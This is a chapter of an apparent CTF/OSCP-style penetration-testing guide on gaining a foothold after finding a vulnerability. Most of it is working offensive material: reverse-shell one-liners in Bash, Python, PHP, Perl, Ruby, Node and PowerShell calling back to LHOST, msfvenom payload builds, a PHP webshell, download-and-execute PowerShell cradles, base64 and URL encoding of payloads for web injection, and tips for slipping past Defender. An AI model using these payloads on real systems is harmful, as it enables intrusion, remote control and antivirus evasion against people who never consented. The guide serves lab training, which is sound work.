# 04 — Foothold, Shells & Post-Exploitation Start

How to go from "I found something" to a stable shell, and what to do in the first 60 seconds after landing on the box.

Companion one-pagers: [reverse-shells.md](../cheatsheets/reverse-shells.md) · [file-transfer.md](../cheatsheets/file-transfer.md)

---

## 1. Exploit Research Workflow

```bash
# Search by product + version
searchsploit "Apache 2.4.49"
searchsploit "OpenSSH 7.9"
searchsploit --nmap nmap/services.xml

# Inspect and copy an exploit
searchsploit -x 50383
searchsploit -m 50383
```

Checklist before firing any public exploit:

1. **Version match** — does the target really run the vulnerable version/build?
2. **Requirements** — auth needed? specific OS/arch? Python 2 vs 3? compilation? external dependencies on the target (web root, writable dir)?
3. **Read the code** — never run an unfamiliar exploit blindly. Look for the callback IP/port, payloads, and anything destructive.
4. **Adapt paths/flags** — set the target URL/IP, `LHOST`, `LPORT`, web root, etc.
5. **Listener ready first.**
6. **Test the smallest trigger** — `id` or a ping/curl callback before a full reverse shell.

Compiling simple exploits:

```bash
gcc exploit.c -o exploit
chmod +x exploit
./exploit
```

If the exploit is a web PoC, read how it sends the request and reproduce it with `curl` (more controllable and reproducible in notes).

### Metasploit quick workflow

```bash
msfconsole -q
msf6 > search type:exploit name:vsftpd
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 > info
msf6 > set RHOSTS $TARGET
msf6 > set LHOST $LHOST
msf6 > set LPORT $LPORT
msf6 > options
msf6 > check
msf6 > exploit
```

Useful commands: `sessions -l`, `sessions -i 1`, `background`, `use multi/handler` (for standalone payloads: `set PAYLOAD ...`, `set LHOST`, `set LPORT`, `run`), `searchsploit` inside msf via `search`. Prefer manual exploits when they are simple; MSF is a convenience, not a requirement.

---

## 2. Listeners

```bash
# Always confirm tun0 IP
export LHOST=$(ip -4 addr show tun0 | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
export LPORT=4444

# Best default: readline-enabled netcat
rlwrap -cAr nc -lvnp $LPORT

# Alternative: ncat
ncat -lvnp $LPORT

# pwncat-cs: auto-stabilizes the shell and adds upload/download/back/etc.
pwncat-cs -lp $LPORT

# Metasploit handler
msfconsole -q -x "use multi/handler; set PAYLOAD linux/x64/shell_reverse_tcp; set LHOST $LHOST; set LPORT $LPORT; run"
```

Keep the listener in its own tmux window, and start it **before** triggering the exploit.

---

## 3. Reverse Shell Payloads

Replace `LHOST`/`LPORT` with your values. Full list with variants: [cheatsheets/reverse-shells.md](../cheatsheets/reverse-shells.md).

```bash
# Bash
bash -i >& /dev/tcp/LHOST/4444 0>&1
bash -c 'bash -i >& /dev/tcp/LHOST/4444 0>&1'

# Netcat / mkfifo
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc LHOST 4444 > /tmp/f
nc -e /bin/sh LHOST 4444

# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("LHOST",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# PHP
php -r '$sock=fsockopen("LHOST",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="LHOST";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Ruby
ruby -rsocket -e 'f=TCPSocket.open("LHOST",4444).to_i; exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Node.js
node -e 'sh=require("child_process").spawn("/bin/sh");s=require("net").connect(4444,"LHOST",()=>{s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s)})'
```

**Windows (PowerShell):**

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('LHOST',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

Nishang-style download-and-run (host `Invoke-PowerShellTcp.ps1` on your HTTP server):

```powershell
powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://LHOST:8000/Invoke-PowerShellTcp.ps1'); Invoke-PowerShellTcp -Reverse -IPAddress LHOST -Port 4444"
```

Base64-encode any PowerShell command (UTF-16LE):

```bash
printf '%s' 'IEX (New-Object Net.WebClient).DownloadString("http://LHOST:8000/shell.ps1")' \
  | iconv -f UTF-8 -t UTF-16LE | base64 -w0
# then: powershell -nop -w hidden -enc <BASE64>
```

**URL-encode a payload for web injection:**

```bash
python3 -c 'import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))' \
  "bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1'"
```

---

## 4. msfvenom Payloads

```bash
# Linux
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o web/shell.elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o web/shell.elf

# Windows
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o web/shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o web/shell.exe
# MSI (for AlwaysInstallElevated)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f msi -o web/shell.msi

# Web
msfvenom -p php/reverse_php LHOST=$LHOST LPORT=$LPORT -f raw -o web/shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o web/shell.war
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o web/shell.elf
```

On Linux targets: `chmod +x shell.elf && ./shell.elf`. On Windows, run `shell.exe` from `cmd` or PowerShell. Remember that default `msfvenom` payloads are heavily signatured — if Defender is active on the box, use PowerShell in-memory techniques or custom compiled tools instead.

---

## 5. Upgrade a Dumb Shell to Full TTY

You have a shell but no tab completion, no `sudo` prompt, no `vim`, and Ctrl+C kills it. Fix it:

```bash
# 1) On target — spawn a PTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# (if python3 isn't there: script -qc /bin/bash /dev/null)

# 2) Press Ctrl+Z to background the shell back to your local prompt

# 3) On local — become raw and bring the shell back
stty raw -echo; fg

# 4) Press Enter twice, then inside the shell:
export TERM=xterm
export SHELL=/bin/bash

# 5) Match local terminal size
# local:
stty size                    # e.g. 40 120
# target:
stty rows 40 cols 120
```

If the display gets garbled: press Enter, type `reset`, Enter. If `python3` is missing on the target, try `python`, `perl -e 'exec "/bin/bash"'`, `script -qc /bin/sh /dev/null`, or `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:LHOST:4444`.

**pwncat-cs** does all of this automatically:

```bash
pwncat-cs -lp 4444
# after catching the shell:
#   help
#   upload local_file remote_file
#   download remote_file local_file
#   run <cmd> / back
```

On Windows, prefer `evil-winrm` when WinRM is open (full-featured shell with upload/download). For plain `cmd`/PowerShell over netcat, use `rlwrap nc -lvnp 4444`.

---

## 6. Webshells

Kali ships ready-made webshells: `ls /usr/share/webshells/` (`php/`, `jsp/`, `aspx/`, `asp/`).

Minimal PHP:

```php
<?php system($_GET['cmd']); ?>
```

Call it:

```bash
curl -s "http://$TARGET/uploads/shell.php?cmd=id"
curl -sG "http://$TARGET/uploads/shell.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1'"
```

For JSP/ASPX, copy from `/usr/share/webshells/` and use the parameter name documented in the file (commonly `cmd`). A webshell is also a great fallback if a reverse shell dies — upload a small PHP/JSP shell and keep it for later.

---

## 7. First 60 Seconds on a Shell

### Linux

```bash
id; whoami; hostname; pwd
cat /etc/os-release; uname -a
ls -la ~; ls -la /home
cat ~/user.txt 2>/dev/null
cat /home/*/user.txt 2>/dev/null
sudo -l 2>/dev/null
ss -tulpn 2>/dev/null || netstat -tulpn
ps aux --sort=-%cpu | head
env
```

- Save the flag: `cat /home/*/user.txt | tee /tmp/user-flag.txt` (then copy it into your notes).
- Get a second, better shell if possible (SSH key, `authorized_keys`, another listener).
- Copy enumeration tools to `/tmp` (not into the web root unless needed) and run them.
- Start [Linux privesc](05-linux-privesc.md).

### Windows

```cmd
whoami
whoami /priv
whoami /groups
hostname
systeminfo
ipconfig /all
net user
net localgroup administrators
type C:\Users\%USERNAME%\Desktop\user.txt
```

PowerShell version:

```powershell
Get-ChildItem C:\Users -Recurse -Filter user.txt -ErrorAction SilentlyContinue
Get-ChildItem Env:
Get-CimInstance Win32_Service | Where-Object {$_.PathName -notmatch '^"'} | Select Name,PathName,State
```

- Run `winPEAS` / `PowerUp` and manually confirm every finding.
- Check `whoami /priv` for juicy tokens (`SeImpersonatePrivilege`, `SeBackupPrivilege`, `SeDebugPrivilege`, ...).
- Start [Windows privesc](06-windows-privesc.md); if domain-joined, collect BloodHound data → [AD](07-active-directory.md).

---

## 8. Shell Survival Tips

- **Keep the original shell.** Before spawning a root shell or running risky things, open a second connection.
- **Don't `kill` your listener** by mistake; use `Ctrl+]`? No — in `nc`, the connection ends when the target dies; keep the listener command in history / tmux window ready to rerun.
- If the shell hangs, try Enter, then Ctrl+C only as a last resort (it may kill the shell).
- Some reverse shells break when the target's network uses a different source; check `ip a` on target and confirm it can reach `$LHOST` (`ping` / `curl http://$LHOST:8000`).
- Use `python3 -m http.server` from your `web/` directory to serve tools. Verify the target can fetch: `curl http://$LHOST:8000/` (Linux) or `iwr http://$LHOST:8000/` (PowerShell).

---

## 9. Fixing Broken Shells

| Problem | Fix |
|---|---|
| No prompt / no output | `python3 -c 'import pty; pty.spawn("/bin/bash")'`, then TTY upgrade |
| Backspace prints `^?` | `stty erase ^?` |
| `sudo` asks for password but hangs | TTY upgrade, or `echo "$P" | sudo -S <cmd>` |
| Reverse shell connects then immediately closes | Listener/payload mismatch (wrong `$LHOST`, port busy, payload needs TTY/callback returns) |
| PowerShell payload blocked / Defender | Try in-memory cradle, `-EncodedCommand`, or a different payload; check `Get-MpComputerStatus` |
| Shell dies on Ctrl+C | Use `Ctrl+Z`? no — with full TTY, Ctrl+C is safe; in dumb shell avoid it |
| Target cannot reach LHOST | Confirm `$LHOST` is tun0; start listener on `0.0.0.0`; check target's routes/firewall |

Next: [05-linux-privesc.md](05-linux-privesc.md) · [06-windows-privesc.md](06-windows-privesc.md)
